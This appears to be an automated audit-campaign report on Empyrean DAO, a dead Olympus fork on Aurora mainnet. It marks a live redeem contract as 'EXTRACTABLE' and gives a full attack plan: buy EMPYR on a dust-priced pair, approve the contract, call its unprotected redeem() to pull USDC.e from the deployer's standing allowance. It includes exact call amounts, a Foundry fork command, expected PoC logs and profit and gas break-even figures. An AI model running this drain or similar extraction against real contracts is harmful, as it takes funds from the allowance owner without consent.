# Empyrean DAO — enabled redeem contract RD4 `0x134DADF0...` drains deployer's standing USDC allowance at fixed $1.40/EMPYR vs dust DEX price

**Campaign:** remaining-defi-categories · **Wave/agent:** 67 / 1 · **Queue/audit rank:** 3300 · **Track:** stablecoins (Reserve Currency)
**Verdict:** EXTRACTABLE · **Confidence:** HIGH · **ex_id:** (assigned by parent; no EX number assigned here)
**Chain:** Aurora mainnet (chainId 1313161554) · **Pinned block:** 231404000 (timestamp 1798657758, 2026-12-30 19:09:18 UTC)

## Protocol / deployment

Empyrean DAO is a dead (2022) Olympus DAO V2 fork on Aurora; DefiLlama lists it under Reserve Currency (`empyrean-dao`, id 1227, deadFrom 2022-05-09) with DefiLlama protocol address EMPYR `0xE9F226...`. All 28 Empyrean contracts are direct CREATE deployments from one EOA deployer `0xD6b8CB253FD756c9f8570b07867968E336d39619` (Blockscout txlist: 23,068 txs, 28 creations; 21 distinct runtime hashes). Core family: EMPYR token, sEMPYR, TimeStaking (verified Olympus Staking fork), Treasury, Distributor, StakingWarmup/Helper, 4 TimeBondDepository, BondingCalculator, 2 claim/whitelist sets, 4 redeem contracts, presale/multisig/test tokens. Full lineage in `addresses/empyrean-dao.json` and `waves/wave_67/work/empyrean-dao/evidence/pinned_state.json`.

Relevant addresses:

| Role | Address |
|---|---|
| EMPYR ERC20 (9 dec; owner=deployer; vault=Treasury) | `0xE9F226a228Eb58d408FdB94c3ED5A18AF6968fE1` |
| sEMPYR (9 dec; rebasing; stakingContract=TimeStaking; initialized) | `0x983945a8bA4480a93cF19d3a0b0968728BE0cAE9` |
| TimeStaking (holds 320,986.213 EMPYR backing 318,287.438 circulating sEMPYR) | `0xD080CBc2885c64510923Ac6F5c8896011f86a6aF` |
| Treasury (holds 10,000,000 XYZ; 0 USDC/TLP/EMPYR) | `0x4606f4e6D43d501b86Fc583f44ae27097A1F9EA7` |
| MultiSigWallet 4/5 (holds 117,751.533 EMPYR + 188,003.536 sEMPYR) | `0x25C55b69E41Ce992425385523EBFbF0a29b389ad` |
| **Redeem RD4 — ENABLED, exploitable** | `0x134DADF075cB331f22934D318D5D463C9c0Fb932` |
| Redeem RD3 — enabled but dead (uses address(0) burn) | `0xE3dEcE49F7474234F8a6F87cF12DC90676Bd536C` |
| Redeem RD1 / RD2 — disabled (slot4 multiplier 0) | `0xf1f5F2292dE7D51Ce0a3a9Ac1C116E53B07a1Ecc` / `0xcA1789B31CdF4536c49E5c82963236387c5D7488` |
| USDC.e (Bridged USDC, 6 dec) | `0xB12BFcA5A55806AaF64E99521918A4bf0fC40802` |
| Trisolaris USDC/EMPYR TLP pair (token0 USDC, token1 EMPYR) | `0x6e46c69FE35eF5BB78D7f35d92645C74245a6567` |
| Deployer/payer EOA (owner of all contracts) | `0xD6b8CB253FD756c9f8570b07867968E336D39619` |

## Bug

Redeem contract RD4 `0x134dadf075cb331f22934d318d5d463c9c0fb932` is a deployed Empyrean-family contract (creation block 84049903 by deployer `0xD6b8...`) with storage:

- slot0 owner = `0xD6b8...`; slot1 = EMPYR; slot2 = USDC.e; slot3 = `0xD6b8...` (payer); slot4 = `0x136e4df82d94bc78` = `1,400,142,262,470,753,400` (enabled; multiplier).

Its public `redeem()` (selector `0xbe040fb0`) has **no access control** and executes:

1. `amount = EMPYR.balanceOf(msg.sender)`
2. `EMPYR.transferFrom(msg.sender, 0x000...dEaD, amount)`
3. `out = amount * slot4 / 1e21` (constant at 0x235 = `0x3635c9adc5dea00000` = 1e21)
4. `USDC.e.transferFrom(slot3 = deployer, msg.sender, out)`

The contract is the legacy fixed-rate redemption window (1 EMPYR = 1.400142 USDC.e) backed by the deployer's standing USDC.e allowance:

- `USDC.e.allowance(deployer, RD4)` at pin = **999,107,354,379,646 raw** (999.1M USDC)
- `USDC.e.balanceOf(deployer)` at pin = **69,978 raw** (0.069978 USDC)
- `EMPYR` allowance from deployer to RD4 = `type(uint256).max` (irrelevant; user pays EMPYR, not deployer)

Meanwhile the only EMPYR DEX liquidity is the Trisolaris USDC/EMPYR pair `0x6e46...`, whose reserves at pin are **78,806 raw USDC** (0.078806 USDC) and **1,211,775,817,488 raw EMPYR** (1,211.775817488 EMPYR) — implied price ≈ 0.00006503 USDC/EMPYR. Thus an unprivileged actor buys EMPYR on the dust pair at ~0.000065 USDC and immediately redeems it through RD4 at 1.400142 USDC, pulling USDC from the deployer's allowance. RD3 `0xe3de...` has identical configuration and multiplier but burns EMPYR to address(0), so its `transferFrom` always reverts with `"ERC20: transfer to the zero address"`; RD1/RD2 are disabled (slot4=0 -> `"not enabled yet"`). RD4 is the live path.

## Exploit path (reproduced on pinned fork)

1. Attacker EOA needs **4 raw USDC.e** (0.000004 USDC) working capital.
2. `USDC.e.transfer(TLP_pair, 4)` — send 4 raw USDC to pair `0x6e46...`.
3. `TLP_pair.swap(0, 49_979_207, attacker, "")` — receive `49,979,207 raw EMPYR` (0.049979207 EMPYR). 4 raw USDC input passes the constant-product invariant for exact-out 49,979,207 raw EMPYR.
4. `EMPYR.approve(RD4, type(uint256).max)`.
5. `RD4.redeem()`:
   - `EMPYR.transferFrom(attacker, 0x…dEaD, 49,979,207)` succeeds (attacker approved RD4; transfer to dead address allowed);
   - `out = 49,979,207 * 1,400,142,262,470,753,400 / 1e21 = 69,977 raw USDC.e`;
   - `USDC.e.transferFrom(deployer, attacker, 69,977)` succeeds (allowance 999,107,354,379,646; deployer balance 69,978; leaves 1 raw USDC in deployer).

No role, signature, oracle, victim, timing, flash loan or whitelist is required. RD4 owner/admin functions (`setRedeemMultiplier`, `transferOwnership`) revert for attacker; the public `redeem()` itself is the permissionless vector.

## Before / after state (block 231404000)

| Item | Before | After | Delta |
|---|---:|---:|---:|
| Attacker USDC.e (raw, 6 dec) | 4 (seed) | 69,977 | **+69,973 raw (+0.069973 USDC)** |
| Deployer USDC.e (raw) | 69,978 | 1 | **−69,977 raw (−0.069977 USDC)** |
| Attacker EMPYR (raw, 9 dec) | 0 | 0 | 0 (49,979,207 bought then burned to `0x…dEaD`) |
| EMPYR token contract USDC.e (raw) | 915,000,000 | 915,000,000 | 0 (locked 915 USDC untouched) |
| TLP USDC reserve (raw) | 78,806 | 78,810 | +4 raw (minus fee accounting in pair) |
| TLP EMPYR reserve (raw) | 1,211,775,817,488 | 1,211,725,838,281 | −49,979,207 raw |
| USDC.e allowance deployer→RD4 (raw) | 999,107,354,379,646 | 999,107,354,379,646 | unchanged (remaining allowance ~999.1M) |
| EMPYR RD4 slot4 multiplier | 1,400,142,262,470,753,400 | same | unchanged |
| EMPYR token contract USDC.e | 915,000,000 | 915,000,000 | 0 (no sweep path exists) |

Custody of the 915 USDC in the EMPYR token contract is unreachable: EMPYR is an OlympusERC20 fork with only ERC20/permit/owner/vault/mint/burn/burnFrom functions and no arbitrary-call/sweep; owner `0xD6b8...` could only set vault (owner-gated) and vault=Treasury cannot make EMPYR contract transfer its USDC.e. That value is real but permanently locked; it is not part of this extraction.

## Economics (pinned block 231404000)

Pinned gas price = `70,000,000 wei` (0.07 gwei); ETH price at pin = `$1,556.4162467` (coingecko:ethereum via coins.llama.fi at timestamp ~1798657809).

- Gross USDC.e extraction: **69,973 raw = $0.069973** (69,977 received − 4 spent; 4 raw = $0.000004 capital, effectively returned in same sequence).
- PoC measured gas (4 calls in one test context): **290,078 gas** → `290,078 * 70e6 wei = 0.00002030546 ETH = $0.031603`; **net = $0.038369** (raw 38,370 USDC micro-units).
- Conservative EOA path (4 separate txs; add 4×21,000 intrinsic = ~374,078 gas): gas cost `0.00002618546 ETH = $0.040755`; **net = $0.029218**.
- Break-even: at 374,078 gas, gas price above **~0.1202 gwei** (or ETH above **~$2,672** at 70M wei) makes net negative; at 290,078 gas thresholds are ~0.1550 gwei / ~$3,446. At pin (0.07 gwei, ETH $1,556) positive.
- Max extractable at pin is capped by deployer EOA USDC.e balance **69,978 raw ($0.069978)** (contract out formula floor leaves 1 raw); cannot exceed that even with unlimited EMPYR because every extra raw of payout reverts `transferFrom` on insufficient deployer balance. After drain, deployer has 1 raw USDC left.
- Capital lockup: 4 raw USDC ($0.000004); no flash loan or flash fee; no slippage beyond pair exact-out; no bridging; no wait/oracle/victim.

## PoC path / reproduction

Harness source: `research/campaigns/remaining-defi-categories/waves/wave_67/work/empyrean-dao/fuzz/test/EmpyreanNegative.t.sol`
Test: `test_redeemExploitPoc` (plus full negative/control suite 15 tests, 4×1,000 fuzz runs, invariant 250×200 = 50,000 calls).

```bash
cd [local-workspace]/research/campaigns/remaining-defi-categories/waves/wave_67/work/empyrean-dao/fuzz
# CI (ci/ci_heavy.sh) failed startup_failure (runs 52819438467 and 52825582585), so local fallback under flock:
flock /tmp/phase6-heavy-2.lock -c '
  anvil --fork-url https://mainnet.aurora.dev --fork-block-number 231404000 --port 18547 --chain-id 1313161554 &
  AP=$!; trap "kill $AP" EXIT
  forge test --fork-url http://127.0.0.1:18547 --match-test "test_redeemExploitPoc" -vvv
'
```

Expected log (from `evidence/forge_full_run.log`):
```
[PASS] test_redeemExploitPoc() (gas: 545692)
Logs:
  poc_gas_used: 290078
  poc_start_usdc_raw: 4
  poc_end_usdc_raw: 69977
  poc_profit_usdc_raw: 69973
  poc_gas_cost_usdc_raw6: 31603
  poc_net_usdc_raw6: 38370
```

State evidence: `waves/wave_67/work/empyrean-dao/evidence/pinned_state.json`; full test log: `waves/wave_67/work/empyrean-dao/evidence/forge_full_run.log`; fuzz/control details: `evidence/forge_full_run.log` plus `test_knownPositiveControlDetectsVulnerableVariant` (mock vulnerable redeem detected by same `_gainDetected` helper).

## Risks / caveats

- **Tiny residual value:** gross $0.069973, net ~$0.029–$0.038 at pinned gas/ETH; capped by deployer USDC.e balance; not protocol TVL or the 915 USDC locked in EMPYR token.
- **Gas-price sensitive:** positive at pinned 0.07 gwei/ETH $1556; break-even ~0.120 gwei (conservative 4-tx path) or ~$2,672 ETH. If the deployer revokes the USDC.e allowance, disables RD4 (setRedeemMultiplier(0)) or moves the remaining 69,978 raw USDC, the path closes.
- **Counterparty is deployer EOA via standing allowance:** The USDC is held by the deployer EOA `0xD6b8...`, not by a protocol vault; RD4 is a protocol-family contract whose public `redeem()` spends that allowance. This is an unprivileged allowance drain of residual admin-held protocol funds, analogous to leftover approvals.
- **No reach to locked 915 USDC:** EMPYR token contract's 915 USDC has no sweep/arbitrary-call path; not claimable.
- **Falsifier:** deployer allowance revoked / RD4 multiplier zero / deployer balance moved / gas above break-even / RD4 bytecode changed from recorded hash.
- **CI note:** GitHub Actions CI helper failed `startup_failure` on both attempts (dogedollar run 52819438467; empyrean-dao run 52825582585); local Foundry/anvil fallback executed under `flock /tmp/phase6-heavy-2.lock` as permitted; no background heavy processes left.
